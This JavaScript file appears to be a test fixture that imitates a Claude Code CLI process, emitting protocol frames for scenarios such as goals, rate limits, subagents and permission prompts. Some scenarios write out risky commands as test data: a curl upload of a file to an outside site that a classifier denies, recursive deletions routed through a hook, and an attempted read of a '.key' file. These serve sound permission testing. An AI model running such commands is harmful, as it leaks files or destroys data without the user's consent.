import { createInterface } from "node:readline";
import { randomUUID } from "node:crypto";
import { appendFileSync, existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import process from "node:process";
import { clearInterval, setInterval, setTimeout } from "node:timers";

const arg = (name) => process.argv.find((value) => value.startsWith(name + "="))?.slice(name.length + 1)
  ?? (process.argv.includes(name) ? process.argv[process.argv.indexOf(name) + 1] : undefined);
const scenario = process.argv[2];
let sessionId = arg("--resume") ?? arg("--session-id") ?? randomUUID();
let model = arg("--model") ?? (scenario === "default-model" ? "big-1" : "one");
let permissions = arg("--permission-mode");
let effort;
let user;
let request;
let hooks = [], hookRequest;
let planning = false;
let left = [];
let turns = 0;
let open = false;
let steered;
let attached;
const reads = [];
const send = (value) => process.stdout.write(JSON.stringify(value) + "\n");
const respond = (message, response = {}) => send({ type: "control_response", response: { subtype: "success", request_id: message.request_id, response } });
const failure = (message, error) => send({ type: "control_response", response: { subtype: "error", request_id: message.request_id, error } });
const log = (event) => { if (process.env.CAPSULE_CLAUDE_TEST_LOG) appendFileSync(process.env.CAPSULE_CLAUDE_TEST_LOG, JSON.stringify(event) + "\n"); };
if (scenario === "old" && arg("--project-config-root")) { process.stderr.write("error: unknown option '--project-config-root'\n"); process.exit(1); }
log({ args: process.argv.slice(3), planTools: process.env.CLAUDE_CODE_ENABLE_TODO_TOOLS });
const finish = (is_error = false) => {
  const result = JSON.stringify({ model, effort, permissions });
  turns += 1;
  send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "answer", role: "assistant", model,
    usage: { input_tokens: 1000 * turns, cache_read_input_tokens: 200, cache_creation_input_tokens: 30, output_tokens: 5 }, content: [{ type: "text", text: result }] } });
  send({ type: "result", subtype: "success", session_id: sessionId, uuid: randomUUID(), user_message_uuid: user.uuid, is_error, ...speed(),
    result, stop_reason: "end_turn", duration_ms: 10, duration_api_ms: 5, num_turns: 1, total_cost_usd: 0,
    usage: { input_tokens: 4, output_tokens: 5, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 }, modelUsage: { [model]: { inputTokens: 1000, outputTokens: 5, cacheReadInputTokens: 0, cacheCreationInputTokens: 0, webSearchRequests: 0, costUSD: 0, contextWindow: 200000, maxOutputTokens: 32000 } }, permission_denials: [] });
  if (scenario === "suggests") send({ type: "prompt_suggestion", session_id: sessionId, uuid: randomUUID(), suggestion: "  Now add\n a test for it " });
};
/** Whether fast mode was asked for, and what each turn of a scenario says became of it. */
let fast = false;
const speeds = { "fast-paused": ["cooldown", "cooldown", "on", "cooldown"], "fast-refused": ["off", "off"] };
const speed = () => { const state = fast ? speeds[scenario]?.[turns - 1] ?? "on" : "off"; return { fast_mode_state: state, ...(fast && state === "off" ? { fast_mode_disabled_reason: "extra_usage_disabled" } : {}) }; };
const result = (fields) => send({ type: "result", subtype: "success", session_id: sessionId, uuid: randomUUID(), is_error: false, result: "", stop_reason: "end_turn",
  duration_ms: 10, duration_api_ms: 5, num_turns: 1, total_cost_usd: 0, usage: { input_tokens: 0, output_tokens: 0, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 },
  modelUsage: {}, permission_denials: [], ...fields });
/*
 * `/goal`, as Claude Code answers it: its own reply names the change, a stop
 * that is not met yet comes back as hook feedback, and how it was judged is
 * only in the saved conversation.
 */
let goal;
const save = (entry) => {
  const folder = path.join(process.env.CLAUDE_CONFIG_DIR, "projects", process.cwd().replace(/[^a-zA-Z0-9]/g, "-"));
  mkdirSync(folder, { recursive: true });
  appendFileSync(path.join(folder, sessionId + ".jsonl"), JSON.stringify({ sessionId, timestamp: new Date().toISOString(), ...entry }) + "\n");
};
const saveGoal = (fields) => save({ type: "attachment", attachment: { type: "goal_status", condition: goal, ...fields } });
const says = (text, by = model) => send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: randomUUID(), role: "assistant", model: by, content: [{ type: "text", text }] } });
const runGoal = (text) => {
  if (text === "clear") {
    says(goal ? `Goal cleared: ${goal}` : "No goal set", "<synthetic>");
    goal = undefined; result({ user_message_uuid: user.uuid }); return;
  }
  goal = text;
  says(`Goal set: ${goal}`, "<synthetic>"); saveGoal({ met: false, sentinel: true });
  says("Working on it.");
  if (scenario === "goal-wait") return;
  send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), isSynthetic: true, message: { role: "user", content: `Stop hook feedback:\n[${goal}]: 2 tests still fail` } });
  says("Fixed them.");
  // Claude may end its turn with the goal still set, to wait for the person.
  if (scenario === "goal-waits") { result({ user_message_uuid: user.uuid }); return; }
  if (scenario === "goal-dropped") {
    send({ type: "system", subtype: "informational", session_id: sessionId, uuid: randomUUID(), level: "warning", content: "Goal cleared after an unrecoverable error (credit balance too low). Run /goal again to continue." });
    goal = undefined; result({ user_message_uuid: user.uuid, is_error: true, result: "Credit balance is too low" }); return;
  }
  if (scenario !== "goal-unsaid") saveGoal(scenario === "goal-failed" ? { met: false, failed: true, reason: "The server is gone." } : { met: true, reason: "All tests pass." });
  goal = undefined; result({ user_message_uuid: user.uuid });
};
let wakeRequest;
const system = (subtype, fields) => send({ type: "system", subtype, session_id: sessionId, uuid: randomUUID(), ...fields });
const usage = (tokens) => ({ inputTokens: tokens, outputTokens: 10, cacheReadInputTokens: 0, cacheCreationInputTokens: 0, webSearchRequests: 0, costUSD: 0, contextWindow: 200000, maxOutputTokens: 32000 });
/** Turns that say one thing beside the reply, by scenario. */
/** Where Claude moved to, once a test has written it down. */
/** The command each `push` scenario runs, with the tool that runs it. */
const pushes = () => scenario === "push-powershell" ? { tool_name: "PowerShell", input: { command: "Remove-Item -Recurse ..\\x" } }
  : { tool_name: "Bash", input: { command: scenario === "push-home" ? `rm -rf ${process.cwd()}/dist` : "git push" } };
const movedTo = () => { try { return readFileSync(process.env.CAPSULE_CLAUDE_TEST_CWD, "utf8"); } catch { return undefined; } };
const written = (id, text) => {
  const stream = (event) => send({ type: "stream_event", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), event });
  stream({ type: "message_start", message: { id } });
  stream({ type: "content_block_delta", index: 0, delta: { type: "text_delta", text } });
};
const BESIDE = {
  // The connection drops twice partway through a reply, and Claude thinks again before it writes it once more.
  "reply-again": () => {
    written("lost", "{\"mo"); BESIDE.retry();
    written("lost-too", "{\"model\":"); BESIDE.retry();
    send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "answer", role: "assistant", model, content: [{ type: "thinking", thinking: "Again" }] } });
  },
  retry: () => system("api_retry", { attempt: 2, max_retries: 10, retry_delay_ms: 20000, error_status: 529, error: "overloaded" }),
  limit: () => send({ type: "rate_limit_event", session_id: sessionId, uuid: randomUUID(), rate_limit_info: { status: "rejected", rateLimitType: "five_hour", resetsAt: 1893495600, utilization: 1 } }),
  allowed: () => send({ type: "rate_limit_event", session_id: sessionId, uuid: randomUUID(), rate_limit_info: { status: "allowed_warning", rateLimitType: "seven_day", resetsAt: 1893495600, utilization: 0.82 } }),
  switched: () => system("model_refusal_fallback", { trigger: "refusal", direction: "sticky", scope: "session", original_model: "one", fallback_model: "two", request_id: null, content: "Switched." }),
  warned: () => { system("informational", { level: "info", content: "Loaded 3 hooks" }); system("informational", { level: "warning", content: "A hook stopped the edit.\nSee its log." }); },
  "switched-local": () => system("model_refusal_fallback", { trigger: "refusal", direction: "retry", scope: "local", original_model: "one", fallback_model: "two", request_id: null, content: "Switched." }),
};
const ELICITS = {
  "elicit-form": { message: "Which board?", mode: "form", requested_schema: { type: "object", required: ["board"], properties: { board: { type: "string", enum: ["Web", "Phone"] } } } },
  "elicit-confirm": { message: "Delete 3 cards?", mode: "form", requested_schema: { type: "object", properties: {} } },
  "elicit-url": { message: "Sign in", mode: "url", url: "https://example.com/connect", elicitation_id: "e" },
};
// Background work ends whenever it likes: here, when a file says so.
if (scenario === "late-wake") {
  const watch = setInterval(() => {
    if (!user || !existsSync(process.env.CAPSULE_CLAUDE_TEST_WAKE)) return;
    clearInterval(watch);
    system("task_notification", { task_id: "build", status: "completed", output_file: "/tmp/build.log", summary: "Build finished" });
    says("The build finished.");
    setTimeout(() => result({ origin: { kind: "task-notification" }, num_turns: 2, result: "The build finished." }), 150);
  }, 5);
}
/** Claude reads nothing else while it works out its context, so a slow answer holds up whatever was sent after it. */
let reading = true;
createInterface({ input: process.stdin }).on("line", (line) => {
  if (!reading) return;
  const message = JSON.parse(line); log(message);
  if (message.type === "control_request") {
    const type = message.request.subtype;
    if (type === "initialize") {
      hooks = message.request.hooks?.PreToolUse ?? [];
      if (scenario === "hang" || process.env.CAPSULE_CLAUDE_TEST_HANG) return;
      respond(message, { commands: [], agents: [], output_style: "default", available_output_styles: [], account: {}, claude_code_version: "fixture",
        models: scenario === "default-model" ? [{ value: "default", resolvedModel: "big-1", displayName: "Default (recommended)", description: "", supportsEffort: true, supportedEffortLevels: ["low", "high"] }, { value: "big", resolvedModel: "big-1", displayName: "Big", description: "" },
          { value: "small", resolvedModel: "small-1", displayName: "Small", description: "" }] : [{ value: "one", displayName: "One", description: "", supportsEffort: true, supportedEffortLevels: ["low", "high"], supportsAutoMode: true, ...(scenario.startsWith("fast") ? { supportsFastMode: true } : {}) },
          { value: "two", displayName: "Two", description: "", supportsEffort: false }] });
    } else if (type === "set_model") {
      if (scenario === "reject") failure(message, "Model denied");
      else { model = message.request.model; effort = undefined; respond(message); }
    } else if (type === "set_permission_mode") { permissions = message.request.mode; respond(message); }
    else if (type === "apply_flag_settings") { if ("effortLevel" in message.request.settings) effort = message.request.settings.effortLevel; if ("fastMode" in message.request.settings) fast = message.request.settings.fastMode; respond(message); }
    else if (type === "interrupt") {
      respond(message, scenario?.startsWith("steer") ? { still_queued: scenario === "steer-stuck" ? [steered] : [] } : undefined);
      if (user) finish();
      open = false;
    }
    else if (type === "get_context_usage" && scenario === "slow-window") reading = false;
    else if (type === "get_context_usage" && scenario === "silent-window") return;
    else if (type === "get_context_usage" && scenario?.startsWith("small-window")) {
      respond(message, { totalTokens: 0, maxTokens: model === "two" ? 150000 : 120000, rawMaxTokens: 200000, model, isAutoCompactEnabled: scenario !== "small-window-off",
        categories: [{ name: "Memory files", tokens: 1200, kind: "used" }, { name: "Messages", tokens: 9000, kind: "used" }, { name: "Skills", tokens: 0, kind: "used" },
          { name: "MCP tools", tokens: 4000, kind: "deferred" }, { name: "Free space", tokens: 105800, kind: "free" }], memoryFiles: [{ path: "/work/app/CLAUDE.md", type: "Project", tokens: 1200 }] });
    }
    else if (type === "get_usage" && scenario === "plan") respond(message, { session: {}, subscription_type: "max", rate_limits_available: true, behaviors: null,
      rate_limits: { five_hour: { utilization: 31, resets_at: "2030-01-01T00:00:00Z" }, seven_day: { utilization: 64, resets_at: "2030-01-05T16:00:00Z" } } });
    else if (type === "stop_task") { respond(message); left = left.filter((task) => task.task_id !== message.request.task_id); system("background_tasks_changed", { tasks: left }); }
    else failure(message, "Unsupported control");
  } else if (message.type === "user") {
    if (scenario === "probe") throw new Error("Discovery sent a prompt");
    if (scenario?.startsWith("steer")) {
      if (!open) {
        user = message; open = true;
        send({ type: "system", subtype: "init", session_id: sessionId, cwd: process.cwd(), model, permissionMode: permissions, effort, tools: [], mcp_servers: [], slash_commands: [], skills: [], plugins: [], uuid: randomUUID() });
        return;
      }
      steered = message.uuid;
      // Taken into the turn, or only queued, as Claude saves each. Nothing on the wire says so before the turn ends.
      if (scenario.startsWith("steer-saved")) {
        const { content } = message.message;
        if (content.includes("(read)")) { save({ type: "attachment", uuid: randomUUID(), attachment: { type: "queued_command", prompt: content, source_uuid: message.uuid, commandMode: "prompt" } }); return; }
        save({ type: "queue-operation", operation: "enqueue", content });
        if (scenario === "steer-saved-crash") process.exit(1);
        return;
      }
      if (scenario === "steer-crash") process.exit(1);
      if (scenario === "steer-fail" || scenario === "steer-fail-on") { open = false; result({ user_message_uuid: user.uuid, is_error: true, result: "Overloaded", ...(scenario === "steer-fail-on" ? { queued_turn_count: 1 } : {}) }); }
      if (scenario === "steer") { open = false; result({ user_message_uuids: [user.uuid, message.uuid], result: `Read: ${message.message.content}` }); }
      if (scenario === "steer-late") {
        // The turn was already ending: it closes, and the message is answered straight after.
        result({ user_message_uuid: user.uuid, queued_turn_count: 1 });
        setTimeout(() => {
          open = false;
          send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), user_message_uuid: message.uuid, message: { id: "late", role: "assistant", model, content: [{ type: "text", text: "Late answer" }] } });
          result({ user_message_uuid: message.uuid, result: "Late answer" });
        }, 50);
      }
      return;
    }
    user = message;
    if (process.env.CLAUDE_CONFIG_DIR) {
      const folder = path.join(process.env.CLAUDE_CONFIG_DIR, "projects", process.cwd().replace(/[^a-zA-Z0-9]/g, "-"));
      mkdirSync(folder, { recursive: true });
      appendFileSync(path.join(folder, sessionId + ".jsonl"), JSON.stringify({ ...message, sessionId, cwd: process.cwd(), timestamp: new Date().toISOString() }) + "\n");
    }
    const typed = typeof message.message.content === "string" ? message.message.content : "";
    if (scenario?.startsWith("goal") && typed.startsWith("/goal")) { runGoal(typed.slice(6)); return; }
    if (typed === "/clear") {
      // The process stays and moves to a new session, which every later frame carries.
      const reset = { type: "conversation_reset", session_id: sessionId, uuid: randomUUID(), new_conversation_id: randomUUID(), trigger: "clear", user_message_uuid: user.uuid };
      sessionId = reset.new_conversation_id;
      const moved = { type: "system", subtype: "init", session_id: sessionId, cwd: process.cwd(), model, permissionMode: permissions, effort,
        tools: [], mcp_servers: [], slash_commands: [], skills: [], plugins: [], uuid: randomUUID() };
      for (const frame of scenario === "clear-init-first" ? [moved, reset] : [reset, moved]) send(frame);
      result({ user_message_uuid: user.uuid }); return;
    }
    send({ type: "system", subtype: "init", session_id: scenario === "wrong-id" ? "other" : sessionId, cwd: movedTo() ?? process.cwd(), model,
      permissionMode: permissions, ...(scenario === "default-model" ? {} : { effort }), tools: [], mcp_servers: [], slash_commands: [], skills: [], plugins: [], uuid: randomUUID() });
    if (scenario === "wait" || scenario === "wrong-id") return;
    if (typed.startsWith("/compact")) {
      send({ type: "system", subtype: "compact_boundary", session_id: sessionId, uuid: randomUUID(), compact_metadata: { trigger: "manual", pre_tokens: 1235, ...(typed === "/compact" ? { post_tokens: 300 } : {}) } });
      result({ user_message_uuid: user.uuid }); return;
    }
    if (scenario === "signed-out") {
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), error: "authentication_failed", message: { id: "auth", role: "assistant", model, content: [{ type: "text", text: "Invalid API key · Please run /login" }] } });
      result({ user_message_uuid: user.uuid, is_error: true, result: "Invalid API key · Please run /login" }); return;
    }
    if (scenario === "no-access") {
      const said = "Your organization does not have access to Claude. Contact your administrator.";
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), error: "authentication_failed", message: { id: "auth", role: "assistant", model: "<synthetic>", content: [{ type: "text", text: said }] } });
      result({ user_message_uuid: user.uuid, is_error: true, api_error_status: 403, result: said }); return;
    }
    if (scenario === "many-steps" || scenario === "tasks") {
      const call = (id, name, input) => send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: `call-${id}`, role: "assistant", model, content: [{ type: "tool_use", id, name, input }] } });
      const answer = (value, ...blocks) => send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), ...(value ? { tool_use_result: value } : {}),
        message: { role: "user", content: blocks.map(([id, content, is_error]) => ({ type: "tool_result", tool_use_id: id, content, ...(is_error ? { is_error } : {}) })) } });
      if (scenario === "many-steps") {
        for (let index = 0; index < 300; index += 1) { call(`b${index}`, "Bash", { command: `echo ${index}` }); answer(undefined, [`b${index}`, index === 299 ? "Exit code 3\nno" : "ok", index === 299]); }
      } else if (turns === 0) {
        call("c1", "TaskCreate", { subject: "Read the code", description: "" }); call("c2", "TaskCreate", { subject: "Change it", description: "" });
        // Two results in one message carry no structured value.
        answer(undefined, ["c1", "Task #1 created successfully: Read the code"], ["c2", "Task #2 created successfully: Change it"]);
        call("u1", "TaskUpdate", { taskId: "1", status: "completed" }); answer({ success: true, taskId: "1", updatedFields: ["status"] }, ["u1", "Updated task #1 status"]);
        call("u2", "TaskUpdate", { taskId: "2", status: "in_progress" }); answer(undefined, ["u2", "No such task", true]);
      } else {
        call("u3", "TaskUpdate", { taskId: "2", status: "completed" }); answer({ success: true, taskId: "2", updatedFields: ["status"] }, ["u3", "Updated task #2 status"]);
        call("c3", "TaskCreate", { subject: "Ship it", description: "" }); answer({ task: { id: "3", subject: "Ship it" } }, ["c3", "Task #3 created successfully: Ship it"]);
      }
      finish(); return;
    }
    if (BESIDE[scenario]) { BESIDE[scenario](); if (process.env.CAPSULE_CLAUDE_TEST_LOG) setTimeout(finish, 30); return; }
    if (ELICITS[scenario]) {
      request = randomUUID();
      send({ type: "control_request", request_id: request, request: { subtype: "elicitation", mcp_server_name: "tracker", ...ELICITS[scenario] } }); return;
    }
    if (scenario === "reply-lost") {
      written("lost", "Half a rep"); BESIDE.retry();
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), error: "server_error", message: { id: "said", role: "assistant", model: "<synthetic>", content: [{ type: "text", text: "Overloaded" }] } });
      result({ user_message_uuid: user.uuid, is_error: true, result: "Overloaded" }); return;
    }
    if (scenario === "task") {
      left = [{ task_id: "watch", task_type: "local_bash", description: "Watch the build" }, { task_id: "own", task_type: "local_bash", description: "Housekeeping", ambient: true }];
      if (JSON.stringify(user.message.content).includes("Start two")) left.push({ task_id: "serve", task_type: "local_bash", description: "Serve the docs" });
      system("background_tasks_changed", { tasks: left });
      finish(); return;
    }
    if (scenario === "limited" || scenario === "limit-hit") {
      if (scenario === "limit-hit") send({ type: "rate_limit_event", session_id: sessionId, uuid: randomUUID(), rate_limit_info: { status: "rejected", rateLimitType: "seven_day", resetsAt: Math.floor(Date.now() / 60_000) * 60 + 3 * 86_400 } });
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), error: "rate_limit", message: { id: "limit", role: "assistant", model: "<synthetic>", content: [{ type: "text", text: "You've hit your limit" }] } });
      result({ user_message_uuid: user.uuid, is_error: true, result: "You've hit your limit" }); return;
    }
    if (scenario?.startsWith("helper")) {
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "spawn-call", role: "assistant", model,
        content: [{ type: "tool_use", id: "spawn", name: "Agent", input: { subagent_type: "reviewer", description: "Review the diff", prompt: "Look", run_in_background: !scenario.startsWith("helpers") } }] } });
      system("task_started", { task_id: "agent-1", tool_use_id: "spawn", description: "Review the diff", subagent_type: "reviewer", task_type: "local_agent", is_backgrounded: !scenario.startsWith("helpers") });
      if (!scenario.startsWith("helpers")) {
        system("background_tasks_changed", { tasks: [{ task_id: "agent-1", task_type: "local_agent", description: "Review the diff" }] });
        request = randomUUID();
        send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: "Bash", input: { command: "ls" }, tool_use_id: "child-tool", agent_id: "agent-1" } });
        if (scenario === "helper-asks") setTimeout(finish, 30);
        return;
      }
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: "spawn", uuid: randomUUID(), message: { id: "child", role: "assistant", model, content: [{ type: "text", text: "Child prose" }, { type: "tool_use", id: "child-read", name: "Read", input: { file_path: "/work/a.ts" } }] } });
      system("task_progress", { task_id: "agent-1", tool_use_id: "spawn", description: "Review the diff", usage: { total_tokens: 700, tool_uses: 1, duration_ms: 5 } });
      if (scenario === "helpers-late") {
        send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { role: "user", content: [{ type: "tool_result", tool_use_id: "spawn", content: "Working in the background." }] } });
        finish(); setTimeout(() => system("task_notification", { task_id: "agent-1", status: "completed", output_file: "", summary: "Reviewed", usage: { total_tokens: 900, tool_uses: 2, duration_ms: 9 } }), 30); return;
      }
      if (scenario === "helpers-fail") { system("task_notification", { task_id: "agent-1", tool_use_id: "spawn", status: "failed", output_file: "", summary: "Out of memory", usage: { total_tokens: 700, tool_uses: 1, duration_ms: 5 } }); finish(); return; }
      send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { role: "user", content: [{ type: "tool_result", tool_use_id: "spawn", content: "No problems." }] } });
      turns += 1;
      result({ user_message_uuid: user.uuid, result: "Done", usage: { input_tokens: 4, output_tokens: 5, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 }, modelUsage: { one: { ...usage(1000 * turns), outputTokens: 10 * turns }, two: { ...usage(200 * turns), outputTokens: turns } } }); return;
    }
    if (scenario === "background") {
      // A background task's bookkeeping result lands inside the user's turn and must not end it.
      result({ origin: { kind: "task-notification" }, num_turns: 0 });
      finish();
      send({ type: "system", subtype: "task_notification", session_id: sessionId, uuid: randomUUID(), task_id: "build", status: "completed", output_file: "/tmp/build.log", summary: "Build finished" });
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "wake", role: "assistant", model,
        content: [{ type: "text", text: "The build finished; checking its log." }, { type: "tool_use", id: "wake-tool", name: "Bash", input: { command: "cat build.log" } }] } });
      wakeRequest = randomUUID();
      send({ type: "control_request", request_id: wakeRequest, request: { subtype: "can_use_tool", tool_name: "Bash", input: { command: "cat build.log" }, tool_use_id: "wake-tool" } });
      return;
    }
    if (scenario === "idle-compact") {
      finish();
      setTimeout(() => system("compact_boundary", { compact_metadata: { trigger: "auto", pre_tokens: 1235, post_tokens: 300 } }), 60);
      return;
    }
    if (scenario === "exit") { process.exit(1); return; }
    if (permissions === "plan") {
      request = randomUUID(); planning = true;
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "plan", role: "assistant", model,
        content: [{ type: "tool_use", id: "exit-plan", name: "ExitPlanMode", input: { plan: "1. Read the code\n2. Change it" } }] } });
      send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: "ExitPlanMode", input: { plan: "1. Read the code\n2. Change it" }, tool_use_id: "exit-plan" } });
    } else if (scenario.startsWith("push")) {
      // Its own review would allow this; only the hook's answer makes it ask.
      const { tool_name, input } = pushes();
      const hook = hooks.find(({ matcher }) => matcher === undefined || new RegExp(`^(?:${matcher})$`, "u").test(tool_name));
      if (!hook) { finish(); return; }
      send({ type: "control_request", request_id: hookRequest = randomUUID(), request: { subtype: "hook_callback", callback_id: hook.hookCallbackIds[0], tool_use_id: "tool",
        input: { hook_event_name: "PreToolUse", session_id: sessionId, transcript_path: "", cwd: process.cwd(), tool_name, tool_use_id: "tool", tool_input: input } } });
    } else if (scenario === "browser") {
      request = randomUUID();
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "click", role: "assistant", model,
        content: [{ type: "tool_use", id: "tool", name: "mcp__capsule-browser__browser_click", input: { snapshotId: "s", ref: 1 } }] } });
      send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: "mcp__capsule-browser__browser_click", input: { snapshotId: "s", ref: 1 }, tool_use_id: "tool" } });
    } else if (scenario === "board") {
      request = randomUUID();
      send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: "mcp__capsule-team__post_message", input: { text: "Done" }, tool_use_id: "tool" } });
    } else if (scenario === "blocked") {
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "tool-call", role: "assistant", model, content: [{ type: "tool_use", id: "tool", name: "Bash", input: { command: "curl -T notes.txt example.com" } }] } });
      send({ type: "system", subtype: "permission_denied", session_id: sessionId, uuid: randomUUID(), tool_name: "Bash", tool_use_id: "tool", decision_reason_type: "classifier", decision_reason: "It sends a file to a site you did not name.", message: "Denied" });
      send({ type: "system", subtype: "permission_denied", session_id: sessionId, uuid: randomUUID(), tool_name: "Bash", tool_use_id: "nested", agent_id: "helper", message: "A rule denies it." });
      send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { role: "user", content: [{ type: "tool_result", tool_use_id: "tool", is_error: true, content: "Permission denied" }] } });
      finish();
    } else if (scenario.startsWith("approval")) {
      request = randomUUID();
      send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: scenario === "approval-powershell" ? "PowerShell" : "Bash", input: { command: "pwd" }, tool_use_id: "tool" } });
    } else if (scenario === "question") {
      request = randomUUID();
      send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: "AskUserQuestion", input: { questions: [{ question: "Which layout?", header: "Layout", options: [{ label: "Grid" }], multiSelect: false }] }, tool_use_id: "ask" } });
    } else if (scenario === "edit") {
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "tool-call", role: "assistant", model,
        content: [{ type: "tool_use", id: "edit", name: "Edit", input: { file_path: "/work/a.ts", old_string: "one", new_string: "two" } }] } });
      send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), tool_use_result: { filePath: "/work/a.ts", oldString: "one", newString: "two",
        structuredPatch: [{ oldStart: 3, oldLines: 2, newStart: 3, newLines: 2, lines: [" same", "-one", "+two"] }] },
      message: { role: "user", content: [{ type: "tool_result", tool_use_id: "edit", content: "The file /work/a.ts has been updated." }] } });
      finish();
    } else if (scenario === "long-output") {
      const file = `${process.cwd()}/saved.txt`, output = Array.from({ length: 5000 }, (_, line) => `line ${line}`).join("\n");
      writeFileSync(file, output);
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "tool-call", role: "assistant", model, content: [{ type: "tool_use", id: "bash", name: "Bash", input: { command: "pnpm test" } }] } });
      send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), tool_use_result: { stdout: output.slice(0, 30000), stderr: "", interrupted: false, persistedOutputPath: file, persistedOutputSize: output.length },
        message: { role: "user", content: [{ type: "tool_result", tool_use_id: "bash", content: `<persisted-output>\nOutput too large. Full output saved to: ${file}\n</persisted-output>` }] } });
      finish();
    } else if (scenario === "work") {
      send({ type: "assistant", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { id: "tool-call", role: "assistant", model,
        content: [{ type: "tool_use", id: "bash", name: "Bash", input: { command: "pnpm build" } }] } });
      send({ type: "user", session_id: sessionId, parent_tool_use_id: null, uuid: randomUUID(), message: { role: "user",
        content: [{ type: "tool_result", tool_use_id: "bash", is_error: true, content: "Exit code 2\nerror: build failed" }] } });
      send({ type: "system", subtype: "compact_boundary", session_id: sessionId, uuid: randomUUID(), compact_metadata: { trigger: "auto", pre_tokens: 180000, post_tokens: 20000 } });
      finish();
    } else finish(scenario === "fail");
  } else if (message.type === "control_response" && hookRequest && message.response.request_id === hookRequest) {
    const answer = message.response.response?.hookSpecificOutput;
    log({ hookAnswer: answer });
    if (answer?.permissionDecision !== "ask") { finish(); return; }
    request = randomUUID();
    send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", ...pushes(), decision_reason: answer.permissionDecisionReason, tool_use_id: "tool" } });
  } else if (message.type === "control_response" && message.response.request_id === wakeRequest) {
    log({ wakeAnswer: message.response.response });
    result({ origin: { kind: "task-notification" }, num_turns: 2, result: "The build log is clean." });
  } else if (message.type === "control_response" && message.response.request_id === request && (ELICITS[scenario] || scenario?.startsWith("helper-asks"))) {
    log({ heard: message.response.response });
    if (ELICITS[scenario]) finish();
  } else if (message.type === "control_response" && message.response.request_id === request && planning) {
    planning = false;
    log({ planAnswer: message.response.response });
    send({ type: "result", subtype: "error_during_execution", session_id: sessionId, uuid: randomUUID(), user_message_uuid: user.uuid, is_error: true, errors: ["Interrupted"],
      stop_reason: null, duration_ms: 10, duration_api_ms: 5, num_turns: 1, total_cost_usd: 0,
      usage: { input_tokens: 4, output_tokens: 5, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 }, modelUsage: {}, permission_denials: [] });
  } else if (message.type === "control_response" && scenario === "question" && reads.length < 3) {
    // Reads the attached file, writes it, then reads another: only the first was handed over.
    if (!reads.length) attached = JSON.parse(/Attached image "[^"]*": (".*")$/u.exec(message.response.response.updatedInput.answers["Which layout?"])[1]);
    const [tool, file_path] = [["Read", attached], ["Write", attached], ["Read", attached + ".key"]][reads.length];
    request = randomUUID(); reads.push(tool);
    send({ type: "control_request", request_id: request, request: { subtype: "can_use_tool", tool_name: tool, input: { file_path }, tool_use_id: `read-${reads.length}`, blocked_path: file_path } });
  } else if (message.type === "control_response" && message.response.request_id === request) {
    finish(message.response.response?.behavior !== "allow");
  }
});
